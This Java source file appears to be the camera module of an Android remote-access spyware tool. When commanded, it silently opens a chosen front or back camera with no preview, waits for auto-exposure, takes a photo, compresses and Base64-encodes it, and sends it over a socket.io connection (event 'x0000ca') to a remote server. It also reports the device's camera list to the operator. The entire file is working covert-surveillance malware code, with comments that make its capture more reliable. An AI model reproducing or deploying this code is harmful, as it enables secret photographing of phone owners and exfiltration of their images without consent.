package androspect.mine.king.androspect;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.ImageFormat;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CaptureRequest;
import android.media.Image;
import android.media.ImageReader;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Log;
import android.view.Surface;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import java.util.Collections;

public class CameraManager {
    private Context context;
    private android.hardware.camera2.CameraManager cameraManager;
    private Handler backgroundHandler;
    private HandlerThread backgroundThread;

    public CameraManager(Context context) {
        this.context = context;
        this.cameraManager = (android.hardware.camera2.CameraManager)
            context.getSystemService(Context.CAMERA_SERVICE);
    }

    private void startBackgroundThread() {
        backgroundThread = new HandlerThread("CameraThread");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());
    }

    private void stopBackgroundThread() {
        if (backgroundThread != null) {
            backgroundThread.quitSafely();
            backgroundThread = null;
            backgroundHandler = null;
        }
    }

    public void startUp(int cameraIndex) {
        startBackgroundThread();
        try {
            String[] ids = cameraManager.getCameraIdList();
            if (cameraIndex >= ids.length) return;
            String cameraId = ids[cameraIndex];

            cameraManager.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(CameraDevice camera) {
                    takePhoto(camera);
                }
                @Override
                public void onDisconnected(CameraDevice camera) { camera.close(); }
                @Override
                public void onError(CameraDevice camera, int error) { camera.close(); }
            }, backgroundHandler);
        } catch (CameraAccessException | SecurityException e) {
            Log.e("CameraManager", "Error: " + e.getMessage());
        }
    }

    private void takePhoto(CameraDevice camera) {
        try {
            ImageReader reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1);
            reader.setOnImageAvailableListener(r -> {
                Image image = r.acquireLatestImage();
                if (image != null) {
                    ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                    byte[] data = new byte[buffer.remaining()];
                    buffer.get(data);
                    image.close();
                    sendPhoto(data);
                }
                camera.close();
                stopBackgroundThread();
            }, backgroundHandler);

            Surface surface = reader.getSurface();
            CaptureRequest.Builder previewBuilder = camera.createCaptureRequest(
                CameraDevice.TEMPLATE_PREVIEW);
            previewBuilder.addTarget(surface);

            CaptureRequest.Builder captureBuilder = camera.createCaptureRequest(
                CameraDevice.TEMPLATE_STILL_CAPTURE);
            captureBuilder.addTarget(surface);
            captureBuilder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);

            camera.createCaptureSession(Collections.singletonList(surface),
                new CameraCaptureSession.StateCallback() {
                    @Override
                    public void onConfigured(CameraCaptureSession session) {
                        try {
                            // WARMUP: Run preview frames first so auto-exposure/focus
                            // can adjust. Without this, many devices return a black or
                            // washed-out image on the first capture.
                            session.setRepeatingRequest(
                                previewBuilder.build(), null, backgroundHandler);

                            // Wait 800ms for auto-exposure to stabilize, then capture
                            backgroundHandler.postDelayed(() -> {
                                try {
                                    session.stopRepeating();
                                    session.capture(
                                        captureBuilder.build(), null, backgroundHandler);
                                } catch (CameraAccessException e) {
                                    Log.e("CameraManager", "Capture failed after warmup");
                                    camera.close();
                                }
                            }, 800);
                        } catch (CameraAccessException e) {
                            Log.e("CameraManager", "Preview failed");
                            camera.close();
                        }
                    }
                    @Override
                    public void onConfigureFailed(CameraCaptureSession session) {
                        camera.close();
                    }
                }, backgroundHandler);
        } catch (CameraAccessException e) {
            Log.e("CameraManager", "Error: " + e.getMessage());
        }
    }

    private void sendPhoto(byte[] data) {
        try {
            Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 20, bos);
            JSONObject object = new JSONObject();
            object.put("image", true);
            // CRITICAL: Use Base64 string instead of raw byte[]
            // Socket.io-client 1.0.2 (EIO3) serializes byte[] as [object Object]
            // when sent inside a JSONObject. Base64 encoding ensures the image
            // data survives JSON serialization and can be decoded on the server.
            object.put("buffer",
                android.util.Base64.encodeToString(bos.toByteArray(),
                    android.util.Base64.NO_WRAP));
            IOSocket.getInstance().getIoSocket().emit("x0000ca", object);
        } catch (Exception e) {
            Log.e("CameraManager", "Send failed: " + e.getMessage());
        }
    }

    public JSONObject findCameraList() {
        try {
            String[] ids = cameraManager.getCameraIdList();
            JSONObject cameras = new JSONObject();
            JSONArray list = new JSONArray();
            cameras.put("camList", true);

            for (int i = 0; i < ids.length; i++) {
                CameraCharacteristics chars = cameraManager.getCameraCharacteristics(ids[i]);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                JSONObject jo = new JSONObject();
                jo.put("id", i);
                if (facing != null && facing == CameraCharacteristics.LENS_FACING_FRONT)
                    jo.put("name", "Front");
                else if (facing != null && facing == CameraCharacteristics.LENS_FACING_BACK)
                    jo.put("name", "Back");
                else
                    jo.put("name", "Other");
                list.put(jo);
            }
            cameras.put("list", list);
            return cameras;
        } catch (Exception e) {
            return null;
        }
    }
}
